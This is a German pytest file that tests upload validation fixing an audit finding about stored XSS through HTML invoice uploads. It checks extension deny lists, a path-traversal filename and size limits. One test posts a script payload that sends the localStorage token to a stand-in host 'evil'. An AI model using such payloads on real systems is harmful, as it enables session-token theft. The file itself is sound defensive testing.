"""
Pruefung hochgeladener Dateien (AUDIT.md #8).

Drei Endpunkte legten Dateien ohne jede Pruefung auf der Platte ab:
Eingangsrechnungen sowie Frachtdokumente und Kunden-Lieferscheine. Die Endung
kam aus dem Dateinamen, der Inhaltstyp aus dem Request - und das Frontend baute
daraus einen Blob und oeffnete ihn. ``blob:``-URLs laufen im Origin der
Anwendung: eine hochgeladene ``rechnung.html`` mit ``text/html`` fuehrte damit
ihr Skript beim naechsten Kollegen aus, der auf "Ansehen" klickt, und kam an
das Token im ``localStorage``.

Reiner Unit-Test, keine Datenbank.
"""
import os
import sys
from pathlib import Path

import pytest
from fastapi import HTTPException

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
os.environ.setdefault("JWT_SECRET", "test-secret")
os.environ.setdefault("MONGO_URL", "mongodb://localhost:27017")

from utils.uploads import (  # noqa: E402
    FALLBACK_MIME,
    MAX_UPLOAD_BYTES,
    UPLOAD_MIME,
    check_size,
    content_type_for,
    pruefe_upload,
    safe_extension,
)


# ---------------------------------------------------------------------------
# Endung
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("name, erwartet", [
    ("rechnung.pdf", ".pdf"),
    ("Scan.PDF", ".pdf"),
    ("beleg.jpeg", ".jpeg"),
    ("daten.xml", ".xml"),
])
def test_erlaubte_endungen(name, erwartet):
    assert safe_extension(name) == erwartet


@pytest.mark.parametrize("name", [
    "rechnung.html", "rechnung.htm", "schad.exe", "skript.js",
    "makro.bat", "seite.php", "x.sh",
])
def test_verbotene_endungen(name):
    """`.html` ist der Kern des Befunds: als Blob im eigenen Origin geoeffnet
    fuehrt sie Skript aus."""
    with pytest.raises(HTTPException) as exc:
        safe_extension(name)
    assert exc.value.status_code == 422


def test_pfad_im_namen_wird_entfernt():
    assert safe_extension("../../etc/passwd.pdf") == ".pdf"
    assert safe_extension(r"C:\\Windows\\system32\\datei.pdf") == ".pdf"


def test_ohne_endung_greift_die_vorgabe():
    assert safe_extension("scan", vorgabe=".pdf") == ".pdf"


def test_ohne_endung_und_ohne_vorgabe_wird_abgelehnt():
    with pytest.raises(HTTPException):
        safe_extension("scan")


# ---------------------------------------------------------------------------
# Inhaltstyp
# ---------------------------------------------------------------------------

def test_typ_kommt_aus_der_endung():
    assert content_type_for(".pdf") == "application/pdf"
    assert content_type_for(".PNG") == "image/png"


def test_unbekannte_endung_wird_heruntergeladen():
    """Alles ohne Eintrag faellt auf octet-stream - der Browser laedt es
    herunter, statt es darzustellen."""
    assert content_type_for(".docx") == FALLBACK_MIME
    assert content_type_for(".zip") == FALLBACK_MIME


def test_kein_html_in_der_typtabelle():
    """Der Kern: `text/html` darf hier nie stehen."""
    assert "text/html" not in UPLOAD_MIME.values()
    assert ".html" not in UPLOAD_MIME


# ---------------------------------------------------------------------------
# Groesse
# ---------------------------------------------------------------------------

def test_groesse_in_ordnung():
    check_size(b"x" * 1024)


def test_zu_gross():
    with pytest.raises(HTTPException) as exc:
        check_size(b"x" * (MAX_UPLOAD_BYTES + 1))
    assert exc.value.status_code == 413


# ---------------------------------------------------------------------------
# Zusammenspiel
# ---------------------------------------------------------------------------

def test_pruefe_upload_liefert_endung_und_typ():
    assert pruefe_upload("rechnung.pdf", b"%PDF-1.4") == (".pdf", "application/pdf")


def test_pruefe_upload_lehnt_html_ab():
    with pytest.raises(HTTPException):
        pruefe_upload("rechnung.html", b"<script>alert(1)</script>")


# ---------------------------------------------------------------------------
# Der Endpunkt
# ---------------------------------------------------------------------------

def _client():
    from starlette.testclient import TestClient

    from models import User, UserPermissions, UserRole
    from routes.helpers.auth import get_current_user
    from server import app

    admin = User(id="a1", email="a@test.de", role=UserRole.ADMIN,
                 permissions=UserPermissions())
    app.dependency_overrides[get_current_user] = lambda: admin
    return TestClient(app)


def test_endpunkt_lehnt_html_upload_ab():
    """Die Pruefung greift, bevor die Datei geschrieben wird."""
    antwort = _client().post(
        "/api/incoming-invoices",
        files={"file": ("rechnung.html",
                        b"<script>fetch('https://evil/?t='+localStorage.token)</script>",
                        "text/html")},
    )
    assert antwort.status_code == 422, antwort.text
    assert "nicht erlaubt" in antwort.json()["detail"]


def test_endpunkt_lehnt_zu_grosse_datei_ab():
    antwort = _client().post(
        "/api/incoming-invoices",
        files={"file": ("gross.pdf", b"x" * (MAX_UPLOAD_BYTES + 1), "application/pdf")},
    )
    assert antwort.status_code == 413, antwort.text
